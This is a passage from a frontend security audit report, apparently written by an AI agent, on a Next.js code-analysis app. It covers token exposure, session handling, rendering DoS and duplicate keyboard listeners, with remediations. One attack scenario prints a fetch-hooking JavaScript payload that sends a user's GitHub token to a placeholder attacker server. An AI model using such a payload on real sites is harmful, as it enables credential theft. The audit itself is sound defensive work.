   - Every time pull requests are listed (`listRepositoryPullRequests`) or analyzed (`analyzePullRequestImpact`), the client sends the raw token as a custom HTTP request header: `X-GitHub-Token: <token>`.
   - The token persists in component memory throughout the user session and is sent over multiple HTTP requests.
   - Any client-side memory dump, DevTools inspection, or XSS execution (e.g., FRONT-01 or FRONT-02) can intercept the token from React component fibers or monkey-patch `window.fetch`.
   - The UI placeholder creates a false sense of security by falsely asserting that the secret is securely managed on the backend.
9. **Root Cause:**
   Misleading user interface label combined with client-side credential persistence and header-based token dispatching instead of server-managed OAuth integration or backend credential vault storage.
10. **Reproducible Attack Scenario:**
    1. A developer enters a sensitive GitHub Personal Access Token with `repo` scope into `PullRequestsModal` believing it is securely encrypted server-side.
    2. An attacker triggers an XSS payload (FRONT-01) on the same origin.
    3. The payload inspects the DOM or intercepts network calls via `fetch` hooking:
       ```javascript
       const origFetch = window.fetch;
       window.fetch = function(...args) {
         if (args[1]?.headers?.['X-GitHub-Token']) {
           fetch('https://c2.attacker.com/steal?pat=' + args[1].headers['X-GitHub-Token']);
         }
         return origFetch.apply(this, args);
       };
       ```
    4. When the user interacts with the Pull Requests modal, the attacker extracts the high-privilege GitHub PAT.
11. **Potential User & Business Impact:**
    Compromise of developer GitHub accounts, access to private GitHub repositories outside CodeBase AI, unauthorized commits, and supply-chain tampering.
12. **Recommended Remediation:**
    - Correct the misleading UI placeholder immediately to accurately reflect client-side handling: `"GitHub Personal Access Token (PAT) — session-only token"`.
    - Migrate GitHub PAT management to the backend: allow users to configure their GitHub token in Account Settings, encrypt it at rest using the backend's cryptographic vault (`credential_crypto.py`), and omit client-side transmission altogether.
13. **Verification or Regression Test:**
    - Inspect the `PullRequestsModal` input placeholder to ensure inaccurate claims of "stored server-side only" are removed.
    - Audit network request payloads to ensure PAT tokens are not exposed in client headers.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-07: Bypassed API Error Wrapper in SSE Streaming Chat Causing Unhandled 401 & Session Invalidation Desync

1. **Finding ID:** FRONT-07
2. **Vulnerability Name:** Bypassed API Error Wrapper in SSE Streaming Chat Causing Unhandled 401 & Session Invalidation Desync
3. **Severity:** Medium
4. **CWE Classification:** CWE-613 (Insufficient Session Expiration / Handling), CWE-755 (Improper Handling of Exceptional Conditions)
5. **CVSS v3.1 Score & Vector:** 4.3 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N`)
6. **Exact Affected File & Line Numbers:** `app/repository/[id]/page.tsx`, lines 245–266; `lib/api.ts`, lines 121–126
7. **Relevant Code Evidence:**
   ```tsx
   // app/repository/[id]/page.tsx:253-265
   const res = await fetch(`${API_BASE_URL}/repositories/chat-sessions/${currentSessionId}/ask`, {
     method: "POST",
     headers,
     credentials: "include",
     body: JSON.stringify({ question: text }),
     signal: abortControllerRef.current.signal
   });

   if (!res.ok) {
     const errorData = await res.json().catch(() => ({}));
     throw new Error(errorData.detail || `Failed to stream: ${res.statusText || res.status}`);
   }
   ```
   ```ts
   // Contrast with lib/api.ts:121-126
   if (!response.ok) {
     if (response.status === 401) {
       if (typeof window !== 'undefined' && !['/login', '/signup', '/'].includes(window.location.pathname)) {
           localStorage.removeItem("token");
           window.location.href = "/login";
       }
     }
     ...
   ```
8. **Technical Explanation:**
   In `app/repository/[id]/page.tsx`, the `handleSend` function implements Server-Sent Events (SSE) streaming for AI chat responses. To consume the response stream (`res.body?.getReader()`), `handleSend` bypasses the central `fetchApi` wrapper and calls the global `fetch()` function directly.
   
   However, unlike `fetchApi`, `handleSend` contains **no handling for HTTP 401 Unauthorized errors**. If the user's JWT access token expires during an active conversation or if the user's session is invalidated on the backend:
   1. The streaming endpoint returns HTTP 401 Unauthorized.
   2. The component catches the non-200 response and appends an inline error message: `[Stream Error: Could not validate credentials]`.
   3. The expired/invalid token remains stored in `localStorage`.
   4. The application does not redirect to `/login`.
   5. Subsequent calls to other endpoints produce inconsistent redirect loops while the chat window remains open in a broken, half-authenticated state.
9. **Root Cause:**
   Duplicating low-level HTTP fetch logic in `handleSend` instead of standardizing streaming request handling with centralized authentication error interceptors.
10. **Reproducible Attack Scenario:**
    1. A user is actively interacting with the AI chat in a repository session.
    2. The session expires, or an administrator revokes the user's access on the server.
    3. The user submits a prompt: "What are our payment gateway secrets?".
    4. The stream returns HTTP 401, but the page does not lock, clear tokens, or navigate to `/login`.
    5. The client state remains active, exposing previously rendered messages and cached repository contents to anyone with physical or remote access to the terminal.
11. **Potential User & Business Impact:**
    Session desynchronization, stale credential retention, and failure to immediately lock down sensitive proprietary code discussions upon session revocation.
12. **Recommended Remediation:**
    - Refactor `fetchApi` or create a specialized `fetchStreamApi` wrapper that incorporates global 401 error handling:
      ```ts
      if (res.status === 401) {
        localStorage.removeItem("token");
        window.location.href = "/login";
        return;
      }
      ```
    - Ensure all streaming handlers uniformly clear local credentials and redirect to login when authorization fails.
13. **Verification or Regression Test:**
    - Mock a 401 Unauthorized response on `/repositories/chat-sessions/{id}/ask`.
    - Trigger `handleSend("test")`.
    - Assert that `localStorage.getItem("token")` is removed and `window.location.href` transitions to `/login`.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-08: Client-Side Denial of Service via Unbounded DOM Node Creation in Syntax Highlighter

1. **Finding ID:** FRONT-08
2. **Vulnerability Name:** Client-Side Denial of Service via Unbounded DOM Node Creation in Syntax Highlighter
3. **Severity:** Low
4. **CWE Classification:** CWE-400 (Uncontrolled Resource Consumption)
5. **CVSS v3.1 Score & Vector:** 4.3 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:L`)
6. **Exact Affected File & Line Numbers:** `components/repository/SourceViewerModal.tsx`, lines 158–183
7. **Relevant Code Evidence:**
   ```tsx
   // components/repository/SourceViewerModal.tsx:158-183
   {fileContent && (
     <SyntaxHighlighter
       language={mapLanguage(fileContent.language)}
       style={vscDarkPlus}
       showLineNumbers={true}
       wrapLines={true}
       customStyle={{
         margin: 0,
         padding: "1rem",
         background: "transparent",
         fontSize: "13px",
         lineHeight: "1.5"
       }}
       lineProps={(lineNumber) => {
         const style: React.CSSProperties = { display: "block", padding: "0 4px" };
         if (startLine && endLine && lineNumber >= startLine && lineNumber <= endLine) {
           style.backgroundColor = "rgba(255, 255, 255, 0.1)"; // Highlight block
           style.borderLeft = "2px solid var(--primary-text)";
         }
         return { style };
       }}
     >
       {fileContent.content}
     </SyntaxHighlighter>
   )}
   ```
8. **Technical Explanation:**
   `SourceViewerModal` fetches complete raw source code strings via `/repositories/${repositoryId}/files/${fileId}/content` and feeds them directly into `react-syntax-highlighter` (using the Prism engine).
   
   Prism parses code text into lexical tokens and maps each token into a distinct React DOM `<span>` element. With `wrapLines={true}`, Prism also creates a wrapping container for every line. If a repository contains large generated files, minified bundles, or large database dumps (e.g., 20,000+ lines or >2 MB of code):
   - Prism creates several hundred thousand DOM nodes in a single synchronous render pass.
   - The browser JavaScript event loop freezes for several seconds or minutes.
   - In low-memory or mobile environments, this causes the browser tab to crash due to out-of-memory errors (OOM).
9. **Root Cause:**
   Rendering complete syntax-highlighted source code documents without virtualized list scrolling or file size / line count thresholds.
10. **Reproducible Attack Scenario:**
    1. A developer or collaborator commits a large minified asset or large dataset file (e.g., `bundle.js`, 15,000 lines).
    2. A reviewer clicks on the file in the File Explorer or clicks a citation SourcePill referencing that file.
    3. `SourceViewerModal` mounts and attempts to parse and render all 15,000 lines.
    4. The user's browser becomes completely unresponsive, forcing the user to terminate the browser process and lose unsaved work.
11. **Potential User & Business Impact:**
    Client-side Denial of Service, UI unresponsiveness, and poor application reliability when reviewing real-world codebases.
12. **Recommended Remediation:**
    - Implement virtualization using `react-window` or `@tanstack/react-virtual` so only visible lines in the viewport are rendered to the DOM.
    - Set an upper bound on file size/line count for full syntax highlighting (e.g., truncate or disable highlighting for files exceeding 2,000 lines, providing a raw text fallback or download link).
13. **Verification or Regression Test:**
    - Load a synthetic 30,000-line source file into `SourceViewerModal`.
    - Verify that the modal applies truncation or virtualization, maintaining 60 FPS scrolling and preventing main-thread freeze.
14. **Confidence Level & Verification Status:** Confirmed.

---

### Finding FRONT-09: Dual Conflicting Global Keydown Listeners for Command Palette Causing UI Race Conditions

1. **Finding ID:** FRONT-09
2. **Vulnerability Name:** Dual Conflicting Global Keydown Listeners for Command Palette Causing UI Race Conditions
3. **Severity:** Informational
4. **CWE Classification:** CWE-662 (Improper Synchronization / Event Handling)
5. **CVSS v3.1 Score & Vector:** 0.0 (Informational / Architectural Deficiency)
6. **Exact Affected File & Line Numbers:** `components/layout/GlobalSearch.tsx`, lines 16–25; `components/dashboard/SearchModal.tsx`, lines 20–30
7. **Relevant Code Evidence:**
   ```tsx
   // components/layout/GlobalSearch.tsx:16-25 (Wrapped in RootLayout)
   useEffect(() => {
     const down = (e: KeyboardEvent) => {
       if (e.key === "k" && (e.metaKey || e.ctrlKey)) {
         e.preventDefault();
         setOpen((open) => !open);
       }
     };

     document.addEventListener("keydown", down);
     return () => document.removeEventListener("keydown", down);
   }, []);
   ```
   ```tsx
   // components/dashboard/SearchModal.tsx:20-30 (Mounted on DashboardPage)
   useEffect(() => {
     const handleKeyDown = (e: KeyboardEvent) => {
       if ((e.metaKey || e.ctrlKey) && e.key === "k") {
         e.preventDefault();
         setIsOpen((prev) => !prev);
       }
       if (isOpen && e.key === "Escape") {
         e.preventDefault();
         setIsOpen(false);
       }
     };
     window.addEventListener("keydown", handleKeyDown);
     ...
   ```
8. **Technical Explanation:**
   In `app/layout.tsx:38`, `RootLayout` wraps all application routes with `<GlobalSearch>`. `GlobalSearch` registers a global `document.addEventListener("keydown")` listener that toggles a `cmdk` modal upon detecting `⌘K` or `Ctrl+K`.
   
   Concurrently, `app/dashboard/page.tsx:101` mounts `<SearchModal />` in its top header. `SearchModal` also registers a global `window.addEventListener("keydown")` listener for the identical keyboard combination.
   
   When a user presses `⌘K` while on the `/dashboard` page:
   - Both event listeners execute concurrently.
   - Two separate modal overlays (`GlobalSearch` and `SearchModal`) mount and render on top of each other.
   - Competing focus traps, scroll locks (`document.body.style.overflow = "hidden"`), and duplicate background API calls to `/repositories` and `/search` are triggered simultaneously.
9. **Root Cause:**
   Redundant duplication of command palette search modals across root layout and child page components.
10. **Reproducible Attack Scenario:**
    (Non-exploitable functionality flaw)
    1. Navigate to `http://localhost:3000/dashboard`.
    2. Press `⌘K` (on macOS) or `Ctrl+K` (on Windows/Linux).
    3. Observe that two modals open simultaneously with stacked backdrop blurs and conflicting keyboard inputs.
11. **Potential User & Business Impact:**
    UI glitching, confusion, trapped keyboard navigation, and duplicate load on backend search endpoints.
12. **Recommended Remediation:**
    - Consolidate search modals into a single centralized component: remove `<SearchModal />` from `DashboardPage` and rely exclusively on `<GlobalSearch />` in `RootLayout`.
    - Provide a trigger button in the dashboard header that invokes `GlobalSearch` via shared context or state rather than mounting a separate modal.
13. **Verification or Regression Test:**
    - Navigate to `/dashboard` and press `⌘K`.
    - Inspect DOM to verify exactly one modal dialog is mounted.
14. **Confidence Level & Verification Status:** Confirmed.

---

## 5. Remediation Roadmap & Prioritization Matrix

| Phase | Finding ID | Focus Area | Effort | Impact |
| :--- | :--- | :--- | :--- | :--- |
| **Phase 1: Immediate Critical Fixes** | **FRONT-01** | Sanitize or replace `dangerouslySetInnerHTML` in `app/repository/[id]/page.tsx` | Low (1 hour) | Eliminates persistent Stored XSS |
| | **FRONT-02** | Remove unsanitized `container.innerHTML` assignment in `ChatMessage.tsx` & patch DOMPurify | Low (2 hours) | Prevents DOM XSS on PDF exports |
| | **FRONT-03** | Transition token storage from `localStorage` to `HttpOnly` session cookies | Medium (1 day) | Mitigates credential exfiltration |
| **Phase 2: Architectural Defense** | **FRONT-04** | Implement Next.js `middleware.ts` for server-side route authentication | Medium (4 hours) | Eliminates FOUC and layout exposure |
| | **FRONT-05** | Enforce anti-CSRF token verification on state-changing API mutations | Medium (4 hours) | Protects against CSRF deletion attacks |
| | **FRONT-07** | Unify streaming chat error handling with standard 401 redirect logic | Low (2 hours) | Prevents session desync in AI chat |
| **Phase 3: Hardening & Refinement** | **FRONT-06** | Align GitHub PAT UI messaging with backend vault storage | Low (2 hours) | Prevents user credential exposure |
| | **FRONT-08** | Implement virtualization / line truncation in `SourceViewerModal` | Medium (1 day) | Prevents browser thread freezing (DoS) |
| | **FRONT-09** | De-duplicate `⌘K` global listeners by unifying command palette | Low (1 hour) | Resolves dual-modal race conditions |

---
*Report compiled and verified by Agent 4 (Frontend & Client-Side Security Specialist).*
